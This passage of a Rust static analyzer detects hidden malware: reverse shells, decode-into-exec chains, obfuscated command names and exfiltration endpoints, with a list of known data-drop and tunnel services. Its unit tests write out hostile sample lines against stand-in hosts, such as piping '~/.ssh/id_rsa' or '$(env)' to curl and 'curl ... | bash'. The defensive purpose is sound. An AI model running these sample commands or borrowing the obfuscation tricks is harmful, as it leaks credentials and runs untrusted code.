                                && a.v(k + 1) == "constructor"
                                && a.punct(k + 2, "]"))
                    };
                    if self.v(i) == "constructor"
                        && (self.punct(i + 1, ".") && self.v(i + 2) == "constructor"
                            || (self.punct(i + 2, "]") && ctor(self, i + 3)))
                    {
                        let at = self.at(i);
                        first(&mut self.sig.hidden_name, at);
                    }
                }
                _ => {}
            }
        }
    }

    // ------------------------------------------------------------ folding

    fn folds(&mut self) {
        if matches!(self.lang, Lang::Shell) {
            return;
        }
        let mut skip = 0;
        let n = self.t.len();
        let mut found: Vec<Found> = Vec::new();
        for i in 0..n {
            if i < skip {
                continue;
            }
            let tk = &self.t[i];
            let start = match tk.kind {
                Kind::Str => !tk.part,
                Kind::Ident => matches!(
                    tk.value.as_ref(),
                    "chr"
                        | "String"
                        | "base64"
                        | "bytes"
                        | "codecs"
                        | "binascii"
                        | "atob"
                        | "Buffer"
                ),
                // A list or a parenthesized expression, not a call or a subscript.
                Kind::Punct => {
                    matches!(tk.value.as_ref(), "[" | "(")
                        && (i == 0 || {
                            let p = &self.t[i - 1];
                            match p.kind {
                                Kind::Ident => matches!(
                                    p.value.as_ref(),
                                    "return"
                                        | "in"
                                        | "yield"
                                        | "await"
                                        | "and"
                                        | "or"
                                        | "not"
                                        | "if"
                                        | "else"
                                        | "case"
                                        | "typeof"
                                        | "of"
                                        | "lambda"
                                ),
                                Kind::Punct => !matches!(p.value.as_ref(), ")" | "]"),
                                _ => false,
                            }
                        })
                }
                _ => false,
            };
            if !start {
                continue;
            }
            let mut f = Folder {
                a: self,
                found: &mut found,
                steps: 0,
            };
            let end = match f.expr(i, 0) {
                Ok(v) => v.end,
                Err(e) => e,
            };
            skip = end.max(i + 1);
        }
        for f in found {
            let v = f.value.as_str();
            let danger = match self.lang {
                Lang::Python => PY_DANGER.contains(&v),
                Lang::Js { .. } => JS_DANGER.contains(&v),
                _ => false,
            };
            // A command line whose program name is hidden, or split across
            // literals (`'cu' + 'rl ...'`), not one merely wrapped.
            let cmd = v.split_whitespace().next().is_some_and(|w| {
                SHELL_DANGER.contains(&base(w))
                    && w != "exec"
                    && w != "source"
                    && (f.hiding || f.first_piece < v.find(w).unwrap_or(0) + w.len())
            });
            if danger || cmd {
                first(&mut self.sig.hidden_name, f.at);
            }
        }
    }

    // ------------------------------------------------------------ driver

    /// Judges the reverse-shell pieces collected while reading the file.
    fn reverse_shells(&mut self) {
        let mut hits: Vec<usize> = Vec::new();
        if self.lang == Lang::Shell {
            if self.rev.tcp_fd
                && let Some(k) = self.rev.fd_interp
            {
                hits.push(k);
            }
            for (interp, net) in self.rev.pipes.values() {
                if *net && let Some(k) = interp {
                    hits.push(*k);
                }
            }
        } else {
            if self.lang == Lang::Go {
                // `cmd.Stdin = conn`
                let n = self.t.len();
                self.rev.link |= (1..n.saturating_sub(1)).any(|k| {
                    self.t[k].kind == Kind::Ident
                        && matches!(self.v(k), "Stdin" | "Stdout" | "Stderr")
                        && self.punct(k - 1, ".")
                        && self.punct(k + 1, "=")
                });
            }
            if self.rev.socket
                && self.rev.link
                && let Some(k) = self.rev.spawn
            {
                hits.push(k);
            }
        }
        for k in hits {
            let at = self.at(k);
            first(&mut self.sig.reverse_shell, at);
        }
    }

    /// Runs every pass. `depth` is how many levels of code in strings
    /// (`sh -c '...'`, `python -c '...'`) are still analyzed.
    fn run(&mut self, depth: u8) -> Result<(), Error> {
        self.brackets();
        self.scopes();
        self.token_sources();
        if self.lang == Lang::Shell {
            self.shell();
        } else {
            self.py_aliases();
            self.calls()?;
            self.assignments();
            self.stores();
            self.returns();
            self.imports();
        }
        self.reverse_shells();
        self.collect_refs();
        self.module_attrs();
        self.flow()?;
        self.strings();
        self.lookups();
        self.folds();
        if depth > 0 {
            let strings = std::mem::take(&mut self.shell_strings);
            for (k, lang, text) in strings {
                let at = self.at(k);
                let v = text.unwrap_or_else(|| self.v(k).to_string());
                if v.len() > 1 << 20 {
                    continue;
                }
                let toks = lex::tokens(lang, &v).map_err(Error::Lex)?;
                let mut inner = Analysis::new(lang, toks);
                inner.run(depth - 1)?;
                let s = inner.sig;
                if s.reverse_shell.is_some() {
                    first(&mut self.sig.reverse_shell, at);
                }
                if s.pickle_decoded.is_some() {
                    first(&mut self.sig.pickle_decoded, at);
                }
                if s.exec_decoded.is_some() {
                    first(&mut self.sig.exec_decoded, at);
                }
                if s.exec_downloaded.is_some() || s.shell_exec_downloaded.is_some() {
                    first(&mut self.sig.exec_downloaded, at);
                }
                if s.send_cred.is_some() {
                    first(&mut self.sig.send_cred, at);
                }
                if s.hidden_name.is_some() {
                    first(&mut self.sig.hidden_name, at);
                }
            }
        }
        self.sig.work = self.spent * 100 / (self.t.len() + 1);
        Ok(())
    }
}

fn obf(sig: &mut Signals, at: usize, kind: &'static str) {
    if sig.obfuscator.is_none_or(|(o, _)| at < o) {
        sig.obfuscator = Some((at, kind));
    }
}

/// `NAME=` or `NAME+=` at the start of a shell word.
fn shell_assignment(w: &str) -> Option<&str> {
    let eq = w.find('=')?;
    let name = w[..eq].strip_suffix('+').unwrap_or(&w[..eq]);
    let mut ch = name.chars();
    let ok = ch
        .next()
        .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        && ch.all(|c| c.is_ascii_alphanumeric() || c == '_');
    ok.then_some(name)
}

/// Names a shell word expands: `$NAME` and `${NAME...}`.
fn shell_refs(w: &str) -> Vec<&str> {
    let b = w.as_bytes();
    let mut out = Vec::new();
    let mut i = 0;
    while i < b.len() {
        if b[i] == b'$' {
            let s = if b.get(i + 1) == Some(&b'{') {
                i + 2
            } else {
                i + 1
            };
            let mut e = s;
            while e < b.len() && (b[e].is_ascii_alphanumeric() || b[e] == b'_') {
                e += 1;
            }
            if e > s {
                out.push(&w[s..e]);
            }
            i = e.max(i + 1);
        } else {
            i += 1;
        }
    }
    out
}

// ---------------------------------------------------------------- folding

struct Fold {
    value: String,
    /// Built from more than one literal, or transformed.
    folded: bool,
    /// Transformed so the text is not visible in any literal: an escape,
    /// a char code, a decoder, a reversal, a join, a replace, a case change.
    hiding: bool,
    /// Length of the first literal piece of a concatenation.
    first_piece: usize,
    end: usize,
}

struct Found {
    value: String,
    at: usize,
    hiding: bool,
    first_piece: usize,
}

enum Val {
    S(String),
    L(Vec<String>),
}

const FOLD_MAX_LEN: usize = 512;
const FOLD_MAX_ITEMS: usize = 512;
const FOLD_MAX_DEPTH: u8 = 4;

struct Folder<'x, 'a> {
    a: &'x Analysis<'a>,
    found: &'x mut Vec<Found>,
    steps: usize,
}

fn rot13(s: &str) -> String {
    s.chars()
        .map(|c| match c {
            'a'..='m' | 'A'..='M' => char::from(c as u8 + 13),
            'n'..='z' | 'N'..='Z' => char::from(c as u8 - 13),
            _ => c,
        })
        .collect()
}

fn b64(s: &str) -> Option<String> {
    let mut out = Vec::new();
    let mut acc = 0u32;
    let mut bits = 0;
    for c in s.bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            b'=' | b'\n' | b'\r' | b' ' => continue,
            _ => return None,
        };
        acc = (acc << 6) | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(u8::try_from((acc >> bits) & 0xff).unwrap_or(0));
        }
        if out.len() > FOLD_MAX_LEN {
            return None;
        }
    }
    Some(String::from_utf8_lossy(&out).into_owned())
}

fn unhex(s: &str) -> Option<String> {
    let s: String = s.chars().filter(|c| !c.is_whitespace()).collect();
    if !s.len().is_multiple_of(2) || s.len() > 2 * FOLD_MAX_LEN {
        return None;
    }
    let bytes: Option<Vec<u8>> = (0..s.len())
        .step_by(2)
        .map(|i| u8::from_str_radix(&s[i..i + 2], 16).ok())
        .collect();
    Some(String::from_utf8_lossy(&bytes?).into_owned())
}

fn num(v: &str) -> Option<u32> {
    let v = v.replace('_', "");
    if let Some(h) = v.strip_prefix("0x").or_else(|| v.strip_prefix("0X")) {
        u32::from_str_radix(h, 16).ok()
    } else if let Some(o) = v.strip_prefix("0o") {
        u32::from_str_radix(o, 8).ok()
    } else {
        v.parse().ok()
    }
}

impl Folder<'_, '_> {
    fn note(&mut self, f: &Fold, at: usize) {
        if f.folded && !f.value.is_empty() {
            self.found.push(Found {
                value: f.value.clone(),
                at: self.a.at(at),
                hiding: f.hiding,
                first_piece: f.first_piece,
            });
        }
    }

    /// term (`+` term)*, and adjacent Python string literals.
    fn expr(&mut self, i: usize, depth: u8) -> Result<Fold, usize> {
        let mut f = self.term(i, depth)?;
        loop {
            self.steps += 1;
            if self.steps > 4 * FOLD_MAX_ITEMS {
                return Err(f.end);
            }
            let j = f.end;
            let adjacent = self.a.lang == Lang::Python
                && self
                    .a
                    .t
                    .get(j)
                    .is_some_and(|t| t.kind == Kind::Str && !t.part)
                && self.a.t.get(i).is_some_and(|t| t.kind == Kind::Str);
            let plus = self.a.punct(j, "+");
            if !(adjacent || plus) {
                break;
            }
            let next = if plus { j + 1 } else { j };
            match self.term(next, depth) {
                Ok(g) => {
                    f.value.push_str(&g.value);
                    if f.value.len() > FOLD_MAX_LEN {
                        return Err(g.end);
                    }
                    f.folded = true;
                    f.hiding |= g.hiding;
                    f.end = g.end;
                }
                Err(_) => break,
            }
        }
        self.note(&f, i);
        Ok(f)
    }

    fn term(&mut self, i: usize, depth: u8) -> Result<Fold, usize> {
        let (val, mut end, mut folded) = self.primary(i, depth)?;
        let mut val = val;
        // Postfix operations.
        loop {
            self.steps += 1;
            if self.steps > 4 * FOLD_MAX_ITEMS {
                return Err(end);
            }
            let a = self.a;
            if a.punct(end, "[")
                && ((a.punct(end + 1, "::")
                    && a.punct(end + 2, "-")
                    && a.v(end + 3) == "1"
                    && a.punct(end + 4, "]"))
                    || (a.punct(end + 1, ":")
                        && a.punct(end + 2, ":")
                        && a.punct(end + 3, "-")
                        && a.v(end + 4) == "1"
                        && a.punct(end + 5, "]")))
            {
                if let Val::S(s) = &val {
                    val = Val::S(s.chars().rev().collect());
                    folded = true;
                }
                end = if a.punct(end + 1, "::") {
                    end + 5
                } else {
                    end + 6
                };
                continue;
            }
            if !(a.punct(end, ".") && a.ident(end + 1) && a.punct(end + 2, "(")) {
                break;
            }
            let m = a.v(end + 1);
            let open = end + 2;
            let close = a.pair[open];
            if close == usize::MAX {
                break;
            }
            let arg_str = |k: usize| {
                a.t.get(k)
                    .filter(|t| t.kind == Kind::Str)
                    .map(|t| t.value.to_string())
            };
            match (m, &mut val) {
                ("join", Val::L(items)) => {
                    let sep = if close == open + 1 {
                        Some(",".to_string())
                    } else {
                        arg_str(open + 1)
                    };
                    let Some(sep) = sep else { break };
                    val = Val::S(items.join(&sep));
                    folded = true;
                }
                ("join", Val::S(sep)) if self.a.lang == Lang::Python => {
                    let sep = sep.clone();
                    let items = self.join_arg(open + 1, close, depth)?;
                    val = Val::S(items.join(&sep));
                    folded = true;
                }
                ("split", Val::S(s))
                    if arg_str(open + 1).as_deref() == Some("") && close == open + 2 =>
                {
                    val = Val::L(s.chars().map(String::from).collect());
                    folded = true;
                }
                ("reverse", Val::L(items)) if close == open + 1 => {
                    items.reverse();
                    folded = true;
                }
                ("decode" | "toString" | "encode", _) => {}
                // A case change alone hides nothing: `'EVAL'.lower()` shows
                // the name to a reader. It only carries a value another
                // transform hides.
                ("lower" | "toLowerCase", Val::S(s)) => {
                    *s = s.to_lowercase();
                }
                ("upper" | "toUpperCase", Val::S(s)) => {
                    *s = s.to_uppercase();
                }
                ("strip" | "trim", Val::S(s)) => {
                    *s = s.trim().to_string();
                }
                ("replace" | "replaceAll", Val::S(s)) => {
                    let (Some(x), Some(y)) = (arg_str(open + 1), arg_str(open + 3)) else {
                        break;
                    };
                    if !a.punct(open + 2, ",") || x.is_empty() {
                        break;
                    }
                    let all = m == "replaceAll" || a.lang == Lang::Python;
                    *s = if all {
                        s.replace(&x, &y)
                    } else {
                        s.replacen(&x, &y, 1)
                    };
                    folded = true;
                }
                _ => break,
            }
            end = close + 1;
        }
        match val {
            Val::S(value) => {
                let first_piece = value.len();
                Ok(Fold {
                    value,
                    folded,
                    hiding: folded,
                    first_piece,
                    end,
                })
            }
            Val::L(_) => Err(end),
        }
    }

    /// The argument of `''.join(...)`: a list or tuple, `map(chr, [...])`,
    /// or `chr(x) for x in [...]`.
    fn join_arg(&mut self, from: usize, to: usize, depth: u8) -> Result<Vec<String>, usize> {
        let a = self.a;
        if a.v(from) == "map"
            && a.punct(from + 1, "(")
            && a.v(from + 2) == "chr"
            && a.punct(from + 3, ",")
        {
            return self.numbers(from + 4).map(|(v, _)| v);
        }
        if a.v(from) == "chr"
            && a.punct(from + 1, "(")
            && a.ident(from + 2)
            && a.punct(from + 3, ")")
            && a.v(from + 4) == "for"
            && a.ident(from + 5)
            && a.v(from + 6) == "in"
        {
            return self.numbers(from + 7).map(|(v, _)| v);
        }
        match self.primary(from, depth)? {
            (Val::L(items), end, _) if end <= to => Ok(items),
            (_, end, _) => Err(end),
        }
    }

    /// `[n, n, ...]` or `(n, ...)` of numbers as characters.
    fn numbers(&mut self, i: usize) -> Result<(Vec<String>, usize), usize> {
        let a = self.a;
        if !(a.punct(i, "[") || a.punct(i, "(")) {
            return Err(i);
        }
        let close = a.pair[i];
        if close == usize::MAX || close - i > 2 * FOLD_MAX_ITEMS {
            return Err(i + 1);
        }
        let mut out = Vec::new();
        let mut k = i + 1;
        while k < close {
            let c = num(a.v(k)).and_then(char::from_u32).ok_or(k)?;
            out.push(c.to_string());
            k += 1;
            if a.punct(k, ",") {
                k += 1;
            }
        }
        Ok((out, close + 1))
    }

    fn primary(&mut self, i: usize, depth: u8) -> Result<(Val, usize, bool), usize> {
        let a = self.a;
        self.steps += 1;
        if depth > FOLD_MAX_DEPTH || self.steps > 4 * FOLD_MAX_ITEMS {
            return Err(i);
        }
        let Some(tk) = a.t.get(i) else { return Err(i) };
        if tk.kind == Kind::Str && !tk.part {
            if tk.value.len() > FOLD_MAX_LEN {
                return Err(i + 1);
            }
            return Ok((Val::S(tk.value.to_string()), i + 1, tk.hidden));
        }
        // chr(N)
        if a.v(i) == "chr" && a.punct(i + 1, "(") && a.punct(i + 3, ")") {
            let c = num(a.v(i + 2)).and_then(char::from_u32).ok_or(i + 2)?;
            return Ok((Val::S(c.to_string()), i + 4, true));
        }
        // String.fromCharCode(n, ...)
        if a.v(i) == "String"
            && a.punct(i + 1, ".")
            && matches!(a.v(i + 2), "fromCharCode" | "fromCodePoint")
        {
            let (chars, end) = self.numbers(i + 3)?;
            return Ok((Val::S(chars.concat()), end, true));
        }
        // Decoders of a literal.
        let lit_call = |name_end: usize| -> Option<(String, Option<String>, usize)> {
            if !a.punct(name_end, "(") {
                return None;
            }
            let close = a.pair[name_end];
            let s = a.t.get(name_end + 1).filter(|t| t.kind == Kind::Str)?;
            let second = if a.punct(name_end + 2, ",") {
                a.t.get(name_end + 3)
                    .filter(|t| t.kind == Kind::Str)
                    .map(|t| t.value.to_string())
            } else {
                None
            };
            (close != usize::MAX).then(|| (s.value.to_string(), second, close + 1))
        };
        let (c, _) = a.callee_at_name(i);
        if let Some(last) = c.last().copied() {
            let name_end = i + 2 * c.len() - 1;
            if let Some((s, second, end)) = lit_call(name_end) {
                let first = c.first().copied().unwrap_or("");
                let decoded = match (first, last) {
                    (
                        _,
                        "b64decode" | "standard_b64decode" | "urlsafe_b64decode" | "decodebytes"
                        | "atob",
                    ) => b64(&s),
                    ("bytes", "fromhex") | (_, "unhexlify" | "a2b_hex") => unhex(&s),
                    ("codecs", "decode")
                        if second.as_deref().is_some_and(|e| e.starts_with("rot")) =>
                    {
                        Some(rot13(&s))
                    }
                    ("Buffer", "from") => match second.as_deref() {
                        Some("base64" | "base64url") => b64(&s),
                        Some("hex") => unhex(&s),
                        _ => None,
                    },
                    _ => None,
                };
                if let Some(d) = decoded {
                    return Ok((Val::S(d), end, true));
                }
            }
        }
        // A list or tuple literal (for join).
        if a.punct(i, "[") || a.punct(i, "(") {
            let close = a.pair[i];
            if close == usize::MAX {
                return Err(i + 1);
            }
            let mut items = Vec::new();
            let mut k = i + 1;
            while k < close {
                let f = self.expr(k, depth + 1)?;
                items.push(f.value);
                if items.len() > FOLD_MAX_ITEMS {
                    return Err(f.end);
                }
                k = f.end;
                if a.punct(k, ",") {
                    k += 1;
                } else if k != close {
                    return Err(k);
                }
            }
            if a.punct(i, "(") && items.len() == 1 {
                // A parenthesized expression.
                let v = items.pop().unwrap_or_default();
                return Ok((Val::S(v), close + 1, false));
            }
            return Ok((Val::L(items), close + 1, false));
        }
        Err(i)
    }
}

impl Analysis<'_> {
    /// The dotted name starting at token `i` (forward), for literal decoders.
    fn callee_at_name(&self, i: usize) -> (Vec<&str>, usize) {
        let mut seg = Vec::new();
        let mut k = i;
        while self.ident(k) {
            seg.push(self.v(k));
            if matches!(self.v(k + 1), "." | "::") && self.ident(k + 2) && seg.len() < 4 {
                k += 2;
            } else {
                break;
            }
        }
        (seg, k)
    }
}

// ---------------------------------------------------------------- blobs, endpoints

fn entropy(s: &[u8]) -> f64 {
    let mut counts = [0usize; 256];
    for &b in s {
        counts[usize::from(b)] += 1;
    }
    let n = s.len() as f64;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

/// A long base64 or hex string that does not decode to media.
pub(crate) fn is_blob(v: &str) -> bool {
    if v.len() < 1024 {
        return false;
    }
    let body: Vec<u8> = v.bytes().filter(|b| !b.is_ascii_whitespace()).collect();
    if body.len() < 1024 {
        return false;
    }
    let hex = body.iter().all(u8::is_ascii_hexdigit);
    let b64set = body
        .iter()
        .all(|&b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'-' | b'_'));
    if !(hex || b64set) {
        return false;
    }
    let e = entropy(&body);
    if hex {
        if body.len() < 2048 || e < 3.5 {
            return false;
        }
        // Raw bytes, not text: a media magic such as PNG's is not UTF-8.
        let head: Vec<u8> = body[..64]
            .chunks(2)
            .filter_map(|p| u8::from_str_radix(std::str::from_utf8(p).ok()?, 16).ok())
            .collect();
        return !matches!(crate::text::magic(&head), Some(crate::text::Magic::Media));
    }
    if e < 5.0 {
        return false;
    }
    let head_len = body.len().min(512) / 4 * 4;
    let head = std::str::from_utf8(&body[..head_len]).unwrap_or("");
    let bytes = b64_bytes(head);
    !matches!(crate::text::magic(&bytes), Some(crate::text::Magic::Media))
}

fn b64_bytes(s: &str) -> Vec<u8> {
    let mut out = Vec::new();
    let mut acc = 0u32;
    let mut bits = 0;
    for c in s.bytes() {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => break,
        };
        acc = (acc << 6) | u32::from(v);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push(u8::try_from((acc >> bits) & 0xff).unwrap_or(0));
        }
    }
    out
}

const EXFIL: &[(&str, &str)] = &[
    ("discord.com/api/webhooks", "discord-webhook"),
    ("discordapp.com/api/webhooks", "discord-webhook"),
    ("webhook.site", "request-catcher"),
    ("pipedream.net", "request-catcher"),
    ("requestbin", "request-catcher"),
    ("requestcatcher.com", "request-catcher"),
    ("beeceptor.com", "request-catcher"),
    ("hookbin.com", "request-catcher"),
    ("ngrok.io", "tunnel"),
    ("ngrok-free.app", "tunnel"),
    ("ngrok.app", "tunnel"),
    ("trycloudflare.com", "tunnel"),
    ("serveo.net", "tunnel"),
    ("localhost.run", "tunnel"),
    ("interact.sh", "oast"),
    ("oast.pro", "oast"),
    ("oast.live", "oast"),
    ("oast.site", "oast"),
    ("oast.online", "oast"),
    ("oast.fun", "oast"),
    ("oast.me", "oast"),
    ("oastify.com", "oast"),
    ("burpcollaborator.net", "oast"),
    ("dnslog.cn", "oast"),
    ("ceye.io", "oast"),
    ("canarytokens.com", "oast"),
    ("pastebin.com/raw", "paste"),
    ("paste.ee/r/", "paste"),
    ("transfer.sh", "file-drop"),
    ("0x0.st", "file-drop"),
    ("file.io", "file-drop"),
    ("temp.sh", "file-drop"),
    ("bashupload.com", "file-drop"),
    ("termbin.com", "file-drop"),
    ("anonfiles", "file-drop"),
];

fn ipv4(s: &str) -> Option<[u8; 4]> {
    let mut out = [0u8; 4];
    let mut parts = s.split('.');
    for o in &mut out {
        let p = parts.next()?;
        if p.is_empty() || p.len() > 3 || !p.bytes().all(|b| b.is_ascii_digit()) {
            return None;
        }
        *o = p.parse().ok()?;
    }
    parts.next().is_none().then_some(out)
}

fn public(ip: [u8; 4]) -> bool {
    let [a, b, c, _] = ip;
    !(a == 0
        || a == 10
        || a == 127
        || a >= 224
        || (a == 100 && (64..128).contains(&b))
        || (a == 169 && b == 254)
        || (a == 172 && (16..32).contains(&b))
        || (a == 192 && b == 168)
        || (a == 192 && b == 0 && c == 2)
        || (a == 198 && (b == 18 || b == 19))
        || (a == 198 && b == 51 && c == 100)
        || (a == 203 && b == 0 && c == 113))
}

/// The EXFIL service names as one case-insensitive alternation, built once:
/// one linear search per string instead of one searcher per name.
static EXFIL_RE: LazyLock<Option<Regex>> = LazyLock::new(|| {
    // One group per name, so the kind comes from the group that matched and
    // not from the matched text (Unicode case folding maps `ſ` to `s`).
    let alt: Vec<String> = EXFIL
        .iter()
        .map(|(n, _)| format!("({})", regex::escape(n)))
        .collect();
    Regex::new(&format!("(?i){}", alt.join("|"))).ok()
});

/// An exfiltration service, or a shell's network redirection to a public raw
/// IPv4 (`/dev/tcp/<ip>/<port>`).
pub(crate) fn endpoint(v: &str) -> Option<&'static str> {
    if v.len() > 1 << 16 {
        return None;
    }
    // A missing automaton cannot happen with these literals; if it did, the
    // signal would be silently lost, so the test `exfil_automaton_builds`
    // pins it.
    if let Some(re) = EXFIL_RE.as_ref() {
        let mut from = 0;
        while let Some(m) = re.find_at(v, from) {
            // The service name starts at a name boundary: `toast.probe` is not `oast.pro`.
            let before = v[..m.start()].chars().next_back();
            if before.is_none_or(|c| !(c.is_alphanumeric() || c == '-' || c == '_')) {
                let group = re.captures_at(v, m.start()).and_then(|c| {
                    (1..c.len()).find(|&g| c.get(g).is_some_and(|g| g.start() == m.start()))
                });
                if let Some(g) = group {
                    return EXFIL.get(g - 1).map(|(_, k)| *k);
                }
            }
            // Retry one character later, so an overlapping name is not skipped.
            from = m.start() + v[m.start()..].chars().next().map_or(1, char::len_utf8);
        }
    }
    // Bash gives `/dev/tcp` and `/dev/udp` meaning only in lower case.
    if let Some(p) = v.find("/dev/tcp/").or_else(|| v.find("/dev/udp/")) {
        let rest = &v[p + 9..];
        if let Some(ip) = rest.split('/').next().and_then(ipv4)
            && public(ip)
        {
            return Some("raw-ip-port");
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sig(lang: Lang, s: &str) -> Signals {
        analyze(lang, s).unwrap()
    }
    const PY: Lang = Lang::Python;
    const JS: Lang = Lang::Js { jsx: true };

    #[test]
    fn python_decode_into_exec() {
        assert!(
            sig(PY, "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))")
                .exec_decoded
                .is_some()
        );
        assert!(sig(PY, "import zlib, base64\np = zlib.decompress(base64.b64decode(b))\ncode = p\nexec(code)").exec_decoded.is_some());
        assert!(sig(PY, "x = '...'[::-1]\neval(x)").exec_decoded.is_some());
        assert!(
            sig(PY, "exec(open('setup_version.py').read())")
                .exec_decoded
                .is_none()
        );
        assert!(
            sig(PY, "data = base64.b64decode(s)\nprint(data)\nexec(other)")
                .exec_decoded
                .is_none()
        );
        assert!(
            sig(PY, "re.compile(base64.b64decode(x))")
                .exec_decoded
                .is_none()
        );
        // A keyword argument is not an assignment.
        assert!(
            sig(PY, "f(x=base64.b64decode(y))\nexec(x)")
                .exec_decoded
                .is_none()
        );
    }

    #[test]
    fn python_download_into_exec_and_shell_strings() {
        assert!(
            sig(
                PY,
                "import urllib.request\nexec(urllib.request.urlopen(u).read())"
            )
            .exec_downloaded
            .is_some()
        );
        assert!(
            sig(PY, "r = requests.get(u)\nsrc = r.text\nexec(src)")
                .exec_downloaded
                .is_some()
        );
        assert!(
            sig(PY, "os.system('curl -s http://x/y | sh')")
                .exec_downloaded
                .is_some()
        );
        assert!(
            sig(
                PY,
                "subprocess.run(['bash', '-c', 'echo aGk= | base64 -d | bash'])"
            )
            .exec_decoded
            .is_some()
        );
        assert!(
            sig(PY, "subprocess.run(['curl', '-o', 'x', u])")
                .exec_downloaded
                .is_none()
        );
    }

    #[test]
    fn js_flows() {
        assert!(sig(JS, "eval(atob('YWxlcnQoMSk='))").exec_decoded.is_some());
        assert!(
            sig(
                JS,
                "const p = Buffer.from(s, 'base64').toString()\nnew Function(p)()"
            )
            .exec_decoded
            .is_some()
        );
        assert!(
            sig(
                JS,
                "const r = await fetch(u)\nconst t = await r.text()\neval(t)"
            )
            .exec_downloaded
            .is_some()
        );
        assert!(
            sig(
                JS,
                "require('child_process').execSync('curl http://x | sh')"
            )
            .exec_downloaded
            .is_some()
        );
        assert!(
            sig(JS, "setTimeout(() => show(atob(x)), 10)")
                .exec_decoded
                .is_none()
        );
        assert!(sig(JS, "setTimeout(atob(x), 10)").exec_decoded.is_some());
        assert!(sig(JS, "/x/.exec(atob(y))").exec_decoded.is_none());
        assert!(
            sig(
                JS,
                "fetch(u, {method: 'POST', body: JSON.stringify(process.env)})"
            )
            .send_cred
            .is_some()
        );
        assert!(
            sig(JS, "spawn(cmd, {env: {...process.env}})")
                .send_cred
                .is_none()
        );
    }

    #[test]
    fn names_are_scoped_and_read_forward() {
        let js = "const sleep = (ms) => new Promise((r) => setTimeout(r, ms));\nasync function f() { const r = await fetch(u); }";
        assert!(sig(JS, js).exec_downloaded.is_none());
        assert!(
            sig(
                JS,
                "function a(e){return eval(e)}\nfunction b(){var e=atob(x)}"
            )
            .exec_decoded
            .is_none()
        );
        assert!(
            sig(JS, "function b(){var e=atob(x); return eval(e)}")
                .exec_decoded
                .is_some()
        );
        let py = "def f(data):\n    exec(data)\n\ndef g():\n    data = b64decode(x)\n";
        assert!(sig(PY, py).exec_decoded.is_none());
        assert!(
            sig(
                PY,
                "def g():\n    data = b64decode(x)\n    if data:\n        exec(data)\n"
            )
            .exec_decoded
            .is_some()
        );
        assert!(
            sig(PY, "exec(data)\ndata = b64decode(x)\n")
                .exec_decoded
                .is_none()
        );
        // A program run with decoded arguments is not code execution.
        assert!(
            sig(PY, "x = b64decode(s)\nsubprocess.run(['ffmpeg', '-i', x])")
                .exec_decoded
                .is_none()
        );
        assert!(
            sig(PY, "x = b64decode(s)\nsubprocess.run(['bash', '-c', x])")
                .exec_decoded
                .is_some()
        );
        assert!(
            sig(PY, "x = b64decode(s)\nsubprocess.run(x, shell=True)")
                .exec_decoded
                .is_some()
        );
    }

    #[test]
    fn go_and_rust_flows() {
        let go = "d, _ := base64.StdEncoding.DecodeString(s)\nexec.Command(\"sh\", \"-c\", string(d)).Run()";
        assert!(sig(Lang::Go, go).exec_decoded.is_some());
        let rs = "let p = base64::decode(s).unwrap();\nCommand::new(\"sh\").arg(\"-c\").arg(String::from_utf8(p).unwrap()).status();";
        assert!(sig(Lang::Rust, rs).exec_decoded.is_some());
        let rs2 = "Command::new(\"git\").arg(\"rev-parse\").output();";
        assert!(sig(Lang::Rust, rs2).exec_decoded.is_none());
    }

    #[test]
    fn shell_flows() {
        let s = |x: &str| sig(Lang::Shell, x);
        assert!(
            s("curl -fsSL https://x/i.sh | bash")
                .shell_exec_downloaded
                .is_some()
        );
        assert!(
            s("curl -fsSL https://x/i.sh | sudo bash -s -- --yes")
                .shell_exec_downloaded
                .is_some()
        );
        assert!(
            s("curl -s https://x/a.json | python3 parse.py")
                .shell_exec_downloaded
                .is_none()
        );
        assert!(
            s("bash <(curl -s https://x)")
                .shell_exec_downloaded
                .is_some()
        );
        assert!(
            s("sh -c \"$(wget -qO- https://x)\"")
                .shell_exec_downloaded
                .is_some()
        );
        assert!(
            s("x=$(curl -s u)\neval \"$x\"")
                .shell_exec_downloaded
                .is_some()
        );
        assert!(s("echo aGVsbG8= | base64 -d | sh").exec_decoded.is_some());
        assert!(
            s("echo aGVsbG8= | base64 -d > out.txt")
                .exec_decoded
                .is_none()
        );
        assert!(
            s("cat ~/.ssh/id_rsa | curl -d @- https://x")
                .send_cred
                .is_some()
        );
        assert!(s("curl -d \"$(env)\" https://x").send_cred.is_some());
        assert!(s("e\"va\"l \"$x\"").hidden_name.is_some());
        assert!(
            s("$(echo Y3VybA== | base64 -d) http://x")
                .exec_decoded
                .is_some()
        );
    }

    #[test]
    fn decoded_flows_across_scopes() {
        let py = [
            "import base64\nexec(base64.b64decode(s))",
            "import base64\nd = base64.b64decode(s)\ndef f():\n    exec(d)\nf()",
            "def f(s):\n    d = base64.b64decode(s)\n    exec(compile(d, 'x', 'exec'))",
            "exec(zlib.decompress(base64.b64decode(s)))",
            "code = marshal.loads(base64.b64decode(s))\nexec(code)",
            "run = lambda s: exec(base64.b64decode(s))",
            "class A:\n    def go(self):\n        exec(base64.b64decode(self.s))",
        ];
        for c in py {
            assert!(sig(PY, c).exec_decoded.is_some(), "missed: {c}");
        }
        let js = [
            "eval(atob(s))",
            "const d = Buffer.from(s, 'base64').toString(); (function () { eval(d) })()",
            "const f = () => eval(atob(s))",
            "new Function(atob(s))()",
            "function run() { const d = atob(s); eval(d) }",
            "const d = atob(s);\nexport default () => { eval(d) }",
            "class A { go() { eval(atob(this.s)) } }",
            "setTimeout(atob(s), 0)",
        ];
        for c in js {
            assert!(sig(JS, c).exec_decoded.is_some(), "missed: {c}");
        }
